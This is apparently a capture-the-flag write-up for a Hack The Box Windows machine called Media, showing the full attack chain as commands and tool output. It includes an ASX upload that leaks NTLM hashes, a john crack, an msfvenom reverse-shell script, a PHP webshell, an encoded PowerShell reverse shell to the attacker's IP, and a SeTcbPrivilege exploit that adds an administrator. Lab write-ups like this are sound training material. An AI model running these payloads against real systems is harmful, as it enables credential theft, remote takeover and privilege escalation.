---
{"dg-publish":true,"permalink":"/ct-fs/htb/media/","dgShowFileTree":true,"dg-note-properties":{}}
---

#windows #windows_media_player #asx_playlists #fileuploadvuln #responder #ntlm_theft #john_the_ripper #john #SeTcbPrivilege #symbolic_links #md5_hashing #predictable_filenames #reverse_shell #powershell #service_accounts 


## Recon
![Pasted image 20261215110320.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261215110320.png)

### Nmap:
```zsh
Nmap scan report for 10.129.234.67
Host is up (0.089s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
80/tcp   open  http          Apache httpd 2.4.56 ((Win64) OpenSSL/1.1.1t PHP/8.1.17)
|_http-server-header: Apache/2.4.56 (Win64) OpenSSL/1.1.1t PHP/8.1.17
|_http-title: ProMotion Studio
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=MEDIA
| Not valid before: 2026-12-14T19:01:34
|_Not valid after:  2027-06-15T19:01:34
|_ssl-date: 2026-12-15T19:07:02+00:00; -35s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: MEDIA
|   NetBIOS_Domain_Name: MEDIA
|   NetBIOS_Computer_Name: MEDIA
|   DNS_Domain_Name: MEDIA
|   DNS_Computer_Name: MEDIA
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-15T19:06:57+00:00
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -35s, deviation: 0s, median: -35s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 204.84 seconds

```
Initial portscanning shows open ports on 22 (ssh), 80 (http) running Apache 2..4.56 and on 3389 Microsoft terminal services. Adding `MEDIA` domain to /etc/hosts.

### Port 80 Web
#### Manual Enumeration
![Pasted image 20261215111421.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261215111421.png)
Visiting the webserver in the browser it appears to be a site for a design studio agency.

![Pasted image 20261215111719.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261215111719.png)
At the bottom we see a hiring portal with a place for a candidate to upload a video CV. This may be a chance for an upload vuln. Let's fire up `caido` to see if we can learn about the logic behind this submit page.

#### Subdirectory enumeration
```zsh
┌──(kali㉿kali)-[~/CTF/HTB/media/scanning]
└─$ gobuster dir -u http://media.htb -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt -x php,html,css,js,txt,json,zip,png,jpg,pdf,sh,py -t 10 | tee ./gobuster_80
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://media.htb
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              js,json,png,pdf,php,css,txt,zip,jpg,sh,py,html
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
# license, visit http://creativecommons.org/licenses/by-sa/3.0/ (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.png (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.json (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.pdf (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.css (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.php (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.zip (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.txt (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.jpg (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.py (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.sh (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.js (Status: 403) [Size: 299]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/.html (Status: 403) [Size: 299]
index.php            (Status: 200) [Size: 18617]
assets               (Status: 301) [Size: 332] [--> http://media.htb/assets/]
css                  (Status: 301) [Size: 329] [--> http://media.htb/css/]
Index.php            (Status: 200) [Size: 18617]
examples             (Status: 503) [Size: 399]
js                   (Status: 301) [Size: 328] [--> http://media.htb/js/]
licenses             (Status: 403) [Size: 418]
Assets               (Status: 301) [Size: 332] [--> http://media.htb/Assets/]
INDEX.php            (Status: 200) [Size: 18617]
CSS                  (Status: 301) [Size: 329] [--> http://media.htb/CSS/]

```

![Pasted image 20261215114625.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261215114625.png)
As you can see, the upload accepts valid video file formats and issues a javascript window to let you know they received it. Initial looks don't seem to leak where the uploads are being stored on the server if at all. Our `gobuster` scan from earlier also doesn't find any directories that would suggest an uploads folder. Let's see if we can manipulate this form to accept different filetypes, see if there's a process executing these uploads on the backend somehow.

## Initial Access
#### NTLM Capture via Windows Media upload
```zsh
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://10.10.14.109\\share\\track.mp3" />
  </entry>
</asx>
```
After much online research and using a hint on HTB we come across a Hacktricks article for stealing NTLM hashes via Editable windows playlist and legacy player files (i.e. asx in our case). I use the POC in the article and include our attack server with a madeup filename. Since we are trying to capture a hash we don't need to actually host that endpoint. 


![Pasted image 20261215134200.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261215134200.png)
We upload our malicious playlist file to the server and wait for a hit on `responder.`'

```zsh
[+] Current Session Variables:
    Responder Machine Name     [WIN-1F73JDVEMHR]
    Responder Domain Name      [K80Y.LOCAL]
    Responder DCE-RPC Port     [47529]

[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.234.67
[SMB] NTLMv2-SSP Username : MEDIA\enox
[SMB] NTLMv2-SSP Hash     : enox::MEDIA:9fb629af8d0f388d:BC611F96E45413820C12BB793DC8163A:0101000000000000806B710BB38CDD010F09C9546F37D43E00000000020008004B0038003000590001001E00570049004E002D0031004600370033004A004400560045004D004800520004003400570049004E002D0031004600370033004A004400560045004D00480052002E004B003800300059002E004C004F00430041004C00030014004B003800300059002E004C004F00430041004C00050014004B003800300059002E004C004F00430041004C0007000800806B710BB38CDD0106000400020000000800300030000000000000000000000000300000DB43C7F33A65F5B81DFAACDA535FC3D135C4BFE1184E02ECA3FBDA9ACD2517E70A001000000000000000000000000000000000000900220063006900660073002F00310030002E00310030002E00310034002E003100300039000000000000000000

```
As we suspected we successfully capture the NTLMv2 hash for user `enox`.

```zsh
┌──(kali㉿kali)-[~/…/HTB/media/loot/hashes]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt enox.hash
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 4 OpenMP threads
Note: Passwords longer than 85 [worst case UTF-8] to 256 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
1234virus@       (enox)     
1g 0:00:00:03 DONE (2026-12-15 16:47) 0.3205g/s 4275Kp/s 4275Kc/s 4275KC/s 12359331..1234juliet
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed
```
We successfully crack enox's password. Let's try and connect over the RDP or SSH ports we found earlier.

### Port 22 SSH
```zsh
┌──(kali㉿kali)-[~/…/HTB/media/loot/hashes]
└─$ ssh enox@MEDIA.htb              
The authenticity of host 'media.htb (10.129.234.67)' can't be established.
ED25519 key fingerprint is: SHA256:2c17FslY2rzanEFkyjgpzSQoyVlsRgRFVJv+0dkFt8A
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'media.htb' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
enox@media.htb's password: 


Microsoft Windows [Version 10.0.20348.4052]
(c) Microsoft Corporation. All rights reserved.

enox@MEDIA C:\Users\enox>net user

User accounts for \\MEDIA

-------------------------------------------------------------------------------
Administrator            DefaultAccount           enox
Guest                    WDAGUtilityAccount       
The command completed successfully.

Directory of C:\Users\enox\Desktop

10/02/2023  10:04 AM    <DIR>          .
10/02/2023  09:26 AM    <DIR>          ..
12/15/2026  11:02 AM                34 user.txt
               1 File(s)             34 bytes
               2 Dir(s)   9,666,826,240 bytes free

```
We successfully authenticate to the server via ssh as `enox` and find `user.txt` sitting on their Desktop.

```zsh
PS C:\Users\enox\Documents> dir


    Directory: C:\Users\enox\Documents


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         10/2/2023   6:00 PM           2841 review.ps1


PS C:\Users\enox\Documents> type review.ps1

```
Poking around the filesystem we find an interesting Powershell script called `review.ps1` that our user has complete control over on our target system.

```zsh
---SNIP---
$todofile="C:\\Windows\\Tasks\\Uploads\\todo.txt"
$mediaPlayerPath = "C:\Program Files (x86)\Windows Media Player\wmplayer.exe"


while($True){

    if ((Get-Content -Path $todofile) -eq $null) {
        Write-Host "Todo is empty."
        Sleep 60 # Sleep for 60 seconds before rechecking
    }
    else {
        $result = Get-Values -FilePath $todofile
        $filename = $result.FileName
        $randomVariable = $result.RandomVariable
        Write-Host "FileName: $filename"
        Write-Host "Random Variable: $randomVariable"

        # Opening the File in Windows Media Player
        Start-Process -FilePath $mediaPlayerPath -ArgumentList "C:\Windows\Tasks\uploads\$randomVariable\$filename"

        # Wait for 15 seconds
        Start-Sleep -Seconds 15

        $mediaPlayerProcess = Get-Process -Name "wmplayer" -ErrorAction SilentlyContinue
        if ($mediaPlayerProcess -ne $null) {
            Write-Host "Killing Windows Media Player process."
            Stop-Process -Name "wmplayer" -Force
        }

        # Task Done
        UpdateTodo -FilePath $todofile # Updating C:\Windows\Tasks\Uploads\todo.txt
        Sleep 15
    }

}

```
Inside it we find a script for the file upload vulnerability that gave us the NTLM has of `enox` earlier. This script is obviously called from scheduled or otherwise triggered task on the system. So what if we change the script to call a reverse shell directly? This may give us a root shell.

```zsh
┌──(kali㉿kali)-[~/CTF/HTB/media/exploit]
└─$ msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.14.109 LPORT=8899 -a x64 -f psh --platform windows -o review.ps1
No encoder specified, outputting raw payload
Payload size: 262332 bytes
Final size of ps1 file: 1230068 bytes
Saved as: review.ps1
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/CTF/HTB/media/exploit]
└─$ python3 -m http.server 8900
Serving HTTP on 0.0.0.0 port 8900 (http://0.0.0.0:8900/) ...

PS C:\Users\enox\Documents> wget http://10.10.14.109:8900/review.ps1 -outfile review.ps1

┌──(kali㉿kali)-[~/CTF/HTB/media/exploit]
└─$ python3 -m http.server 8900
Serving HTTP on 0.0.0.0 port 8900 (http://0.0.0.0:8900/) ...
10.129.234.67 - - [15/Dec/2026 17:38:26] "GET /review.ps1 HTTP/1.1" 200 -

```
We start by creating a reverse shell payload in `msfvenom` using the `ps1` format and making sure it's output to a file named `review.ps1`. From there we host it on a simple http server from Python, and then finally we download it to our victim machine via `wget` in powershell and replace the original script with our own malicious one.

```zsh
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.10.14.109:8899 
[*] Meterpreter session 1 opened (10.10.14.109:8899 -> 10.129.234.67:51245) at 2026-12-15 17:57:48 -0500

meterpreter > shell
Process 2896 created.
Channel 1 created.
Microsoft Windows [Version 10.0.20348.4052]
(c) Microsoft Corporation. All rights reserved.

C:\Users\enox>whoami
whoami
media\enox


```
I instantly receive a call back to our `multi/handler` listener once we put our malicious script in the folder. However, this task runs simply under `enox` user's context and gives the same level of access, but yay persistence I guess...


## Lateral Movement
### File Write Permissions Abuse + Predictable obscurity

```zsh
PS C:\xampp\htdocs> cat index.php
<?php
error_reporting(0);

    // Your PHP code for handling form submission and file upload goes here.
    $uploadDir = 'C:/Windows/Tasks/Uploads/'; // Base upload directory

    if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_FILES["fileToUpload"])) {
        $firstname = filter_var($_POST["firstname"], FILTER_SANITIZE_STRING);
        $lastname = filter_var($_POST["lastname"], FILTER_SANITIZE_STRING);
        $email = filter_var($_POST["email"], FILTER_SANITIZE_STRING);

        // Create a folder name using the MD5 hash of Firstname + Lastname + Email
        $folderName = md5($firstname . $lastname . $email);

        // Create the full upload directory path
        $targetDir = $uploadDir . $folderName . '/';

        // Ensure the directory exists; create it if not
        if (!file_exists($targetDir)) {
            mkdir($targetDir, 0777, true);
        }

        // Sanitize the filename to remove unsafe characters
        $originalFilename = $_FILES["fileToUpload"]["name"];
        $sanitizedFilename = preg_replace("/[^a-zA-Z0-9._]/", "", $originalFilename);


        // Build the full path to the target file
        $targetFile = $targetDir . $sanitizedFilename;

        if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $targetFile)) {
            echo "<script>alert('Your application was successfully submitted. Our HR shall review your video and get back to you.');</script>";

            // Update the todo.txt file
            $todoFile = $uploadDir . 'todo.txt';
            $todoContent = "Filename: " . $originalFilename . ", Random Variable: " . $folderName . "\n";

            // Append the new line to the file
            file_put_contents($todoFile, $todoContent, FILE_APPEND);
        } else {
            echo "<script>alert('Uh oh, something went wrong... Please submit again');</script>";
        }
    }
    ?>

```
Analysis of our main `index.php` in the web app we can see the actual scripting source code at the top of the HTML inside it. Immediately we notice two major pieces of intel. 1. ` $uploadDir = 'C:/Windows/Tasks/Uploads/'; // Base upload directory` our base directory is at this address and 2. `$folderName = md5($firstname . $lastname . $email);` the function used to "randomize" the upload filenames is using a very basic and predictable md5 hashing algorithm. Moreover we know that now they aren't truly random and that each folder name should be static as long as we consistently use the same contact info when uploading.

```zsh
PS C:\Windows\Tasks\Uploads> icacls *
9ed7cfed11798adad336cecc7d274ce4 Everyone:(I)(OI)(CI)(F)
                                 BUILTIN\Administrators:(I)(F)
                                 BUILTIN\Administrators:(I)(OI)(CI)(IO)(F)
                                 NT AUTHORITY\SYSTEM:(I)(F)
                                 NT AUTHORITY\SYSTEM:(I)(OI)(CI)(IO)(F)
                                 MEDIA\enox:(I)(F)
                                 CREATOR OWNER:(I)(OI)(CI)(IO)(F)

todo.txt Everyone:(I)(F)
         BUILTIN\Administrators:(I)(F)
         NT AUTHORITY\SYSTEM:(I)(F)
         MEDIA\enox:(I)(F)

Successfully processed 2 files; Failed processing 0 files


d-----        12/16/2026  12:07 PM                9ed7cfed11798adad336cecc7d274ce4
-a----        12/16/2026  12:07 PM              0 todo.txt


PS C:\Windows\Tasks\Uploads> Remove-Item .\9ed7cfed11798adad336cecc7d274ce4\ -Recurse


PS C:\Windows\Tasks\Uploads> New-Item -Itemtype Junction -Path "C:\Windows\Tasks\Uploads\9ed7cfed11798adad336cecc7d274ce4" -Target "C:\xampp\htdocs"


    Directory: C:\Windows\Tasks\Uploads


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d----l        12/16/2026  12:36 PM                9ed7cfed11798adad336cecc7d274ce4

```
Because analyzing the source for the webapp revealed the proper location for the upload directory and gave us a predictable hashing algorithm for it's naming convention; and because we notice via `icacls` that our current user `enox` has full control over the Uploads directory, we can abuse Windows Symbolic Links to gain write access into `C:\xampp\htdocs` by linking our known directory name from our previous upload to htdocs we can essentially upload a webshell directly to the web app to get execution as whatever service account is running this app as opposed to `enox`.

```zsh
┌──(kali㉿kali)-[~/…/HTB/media/exploit/LPE]
└─$ cat cmd.php   
<?php system ($_GET['cmd']); ?>

```
We start by creating a php webshell file on our attack machine.

![Pasted image 20261216124308.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261216124308.png)
We then upload the shell file making sure to use the exact same contact info from before so that the md5 sum file name is the same as our symbolic link.

```zsh
PS C:\Windows\Tasks\Uploads> ls C:\xampp\htdocs


    Directory: C:\xampp\htdocs


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         10/2/2023  10:27 AM                assets
d-----         10/2/2023  10:27 AM                css
d-----         10/2/2023  10:27 AM                js
-a----        12/16/2026  12:43 PM             32 cmd.php
-a----        10/10/2023   5:00 AM          20563 index.php
```
As you can see we successfully uploaded `cmd.php` to htdocs directly.

```zsh
┌──(kali㉿kali)-[~/…/HTB/media/exploit/LPE]
└─$ curl -v http://MEDIA.htb/cmd.php?cmd=whoami
* Host MEDIA.htb:80 was resolved.
* IPv6: (none)
* IPv4: 10.129.234.67
*   Trying 10.129.234.67:80...
* Established connection to MEDIA.htb (10.129.234.67 port 80) from 10.10.14.109 port 56940 
> GET /cmd.php?cmd=whoami HTTP/1.1
> Host: MEDIA.htb
> User-Agent: curl/8.24.0-rc2
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Wed, 16 Dec 2026 20:44:33 GMT
< Server: Apache/2.4.56 (Win64) OpenSSL/1.1.1t PHP/8.1.17
< X-Powered-By: PHP/8.1.17
< Content-Length: 28
< Content-Type: text/html; charset=UTF-8
< 
nt authority\local service
* Connection #0 to host MEDIA.htb:80 left intact
```
Finally a curl command to our newly made endpoint using the `cmd=` param we confirm RCE on the server as `nt authority\local service`. Let's get a reverse shell.

```zsh
┌──(kali㉿kali)-[~/…/HTB/media/exploit/LPE]
└─$ curl -v http://MEDIA.htb/cmd.php?cmd=powershell%20-e%20JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQAwADkAIgAsADkAMAAwADEAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA
* Host MEDIA.htb:80 was resolved.
* IPv6: (none)
* IPv4: 10.129.234.67
*   Trying 10.129.234.67:80...
* Established connection to MEDIA.htb (10.129.234.67 port 80) from 10.10.14.109 port 57058 
> GET /cmd.php?cmd=powershell%20-e%20JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQAwADkAIgAsADkAMAAwADEAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA HTTP/1.1
> Host: MEDIA.htb
> User-Agent: curl/8.24.0-rc2
> Accept: */*
> 
* Request completely sent off



┌──(kali㉿kali)-[~/…/HTB/media/exploit/LPE]
└─$ nc -lnvp 9001
listening on [any] 9001 ...
connect to [10.10.14.109] from (UNKNOWN) [10.129.234.67] 51831

PS C:\xampp\htdocs> whoami
nt authority\local service
PS C:\xampp\htdocs> 

```
Using a base64 and URL encoded powershell (powershell #3) payload from [revshells](https://revshells.com) we successfully get a shell as `service` on this machine. Let's enumerate our privs to see if we can escalate.

## Privilege Escalation
### SeTcbPrivilege Abuse
```zsh
PS C:\xampp\htdocs> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State   
============================= =================================== ========
SeTcbPrivilege                Act as part of the operating system Disabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled 
SeCreateGlobalPrivilege       Create global objects               Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set      Disabled
SeTimeZonePrivilege           Change the time zone                Disabled

```
We see a standard set of privileges except for one `SeTcpPrivilege`.

>[!Note]
>![Pasted image 20261216125002.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261216125002.png)
>![Pasted image 20261216125304.png](/img/user/CTFs/HTB/Images/Media%20Images/Pasted%20image%2020261216125304.png)
>As you can see, this privilege set basically says "Act as part of the OS" meaning this is one of the highest level privileges we can have on the system.

```zsh
┌──(kali㉿kali)-[~/…/media/exploit/LPE/tcb-lpe]
└─$ ls
total 1.9M
4.0K drwxrwxr-x 3 kali kali 4.0K Dec 16 15:58 .
4.0K drwxrwxr-x 3 kali kali 4.0K Dec 16 15:54 ..
4.0K drwxrwxr-x 7 kali kali 4.0K Dec 16 15:58 .git
4.0K -rw-rw-r-- 1 kali kali    7 Dec 16 15:54 .gitignore
4.0K -rw-rw-r-- 1 kali kali   61 Dec 16 15:54 go.mod
4.0K -rw-rw-r-- 1 kali kali  153 Dec 16 15:54 go.sum
8.0K -rw-rw-r-- 1 kali kali 7.9K Dec 16 15:54 main.go
4.0K -rw-rw-r-- 1 kali kali   84 Dec 16 15:54 Makefile
4.0K -rw-rw-r-- 1 kali kali  798 Dec 16 15:54 README.md
1.8M -rwxrwxr-x 1 kali kali 1.8M Dec 16 15:58 tcb.exe
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/…/media/exploit/LPE/tcb-lpe]
└─$ python3 -m http.server 8900
Serving HTTP on 0.0.0.0 port 8900 (http://0.0.0.0:8900/) ...
10.129.234.67 - - [16/Dec/2026 15:59:56] "GET /tcb.exe HTTP/1.1" 200 -


PS C:\xampp\htdocs> wget http://10.10.14.109:8900/tcb.exe -outfile tcb.exe
PS C:\xampp\htdocs> ls


    Directory: C:\xampp\htdocs


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         10/2/2023  10:27 AM                assets                                                               
d-----         10/2/2023  10:27 AM                css                                                                  
d-----         10/2/2023  10:27 AM                js                                                                   
-a----        12/16/2026  12:43 PM             32 cmd.php                                                              
-a----        10/10/2023   5:00 AM          20563 index.php                                                            
-a----        12/16/2026  12:59 PM        1884160 tcb.exe 
```
We begin by downloading and using `make` on our attack machine to compile `tcp.exe` we then transfer it over to our target as `local service` into htdocs.

```zsh
PS C:\xampp\htdocs> net localgroup Administrators
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
The command completed successfully.
```
As a sanity check we see that, so far, the only user in the local administrators group is `Administrator`.

```zsh
PS C:\xampp\htdocs> .\tcb.exe "C:\Windows\system32\cmd.exe /c net localgroup administrators enox /add"
[+] SeTcbPrivilege enabled
[+] AcquireCredentialsHandleW hooked
[+] Connected to service control manager
[+] Created service 'AAATcb' with command 'C:\Windows\system32\cmd.exe /c net localgroup administrators enox /add'.
[!] StartService returned an error, but the command should have been executed. Check it yourself! Error: The service did not respond to the start or control request in a timely fashion..
[+] Service deleted successfully.
PS C:\xampp\htdocs> net localgroup Administrators
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
enox
The command completed successfully.

```
We use the command listed in the PoC that we found on github based on a hackingarticles blog and we successfully add `enox` to the local admins group.

```zsh
Microsoft Windows [Version 10.0.20348.4052]
(c) Microsoft Corporation. All rights reserved.

enox@MEDIA C:\Users\enox>whoami /groups

GROUP INFORMATION
-----------------

Group Name                                                    Type             SID          Attributes
============================================================= ================ ============ ===============================================================
Everyone                                                      Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account and member of Administrators group Well-known group S-1-5-114    Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                                        Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Users                                                 Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                                          Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                              Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                                Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account                                    Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication                              Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level                          Label            S-1-16-12288

enox@MEDIA C:\Users\enox>dir ../Administrator/Desktop
Parameter format not correct - "ministrator".

enox@MEDIA C:\Users\enox>dir ..\Administrator\Desktop
 Volume in drive C has no label.
 Volume Serial Number is EAD8-5D48

 Directory of C:\Users\Administrator\Desktop

10/02/2023  10:04 AM    <DIR>          .
10/01/2023  10:48 PM    <DIR>          ..
12/16/2026  11:25 AM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   9,978,220,544 bytes free

```
We then reauth via SSH as `enox` and find that we now are part of administrators and have permissions to access `C:\Users\Administrator\Desktop\root.txt`. pwned.


## Final Thoughts
>[!Takeaways]
>- Hate a red herring (looking at you RDP).
>- Whenever you're evaluating windows media uploads try the `.asx` file vuln that forces preauth for responder
>- Whenever you get a session without domain svcs and the traditional bloodhound pathway, go back to the initial access vector and see if there are opportunities to lateral or escalate.
>- If you can control your uploads and the directories they land in in a windows env, see if you can use symbolic links to attach it to a jucier target directory (`xampp/htdocs` in our case) to get a shell as a service acct.
>- Services almost always have better permissions sets than regular users
>- Be on the lookout for ` SeTcbPrivilege` when enumerating privs. This is a VERY high value permission.



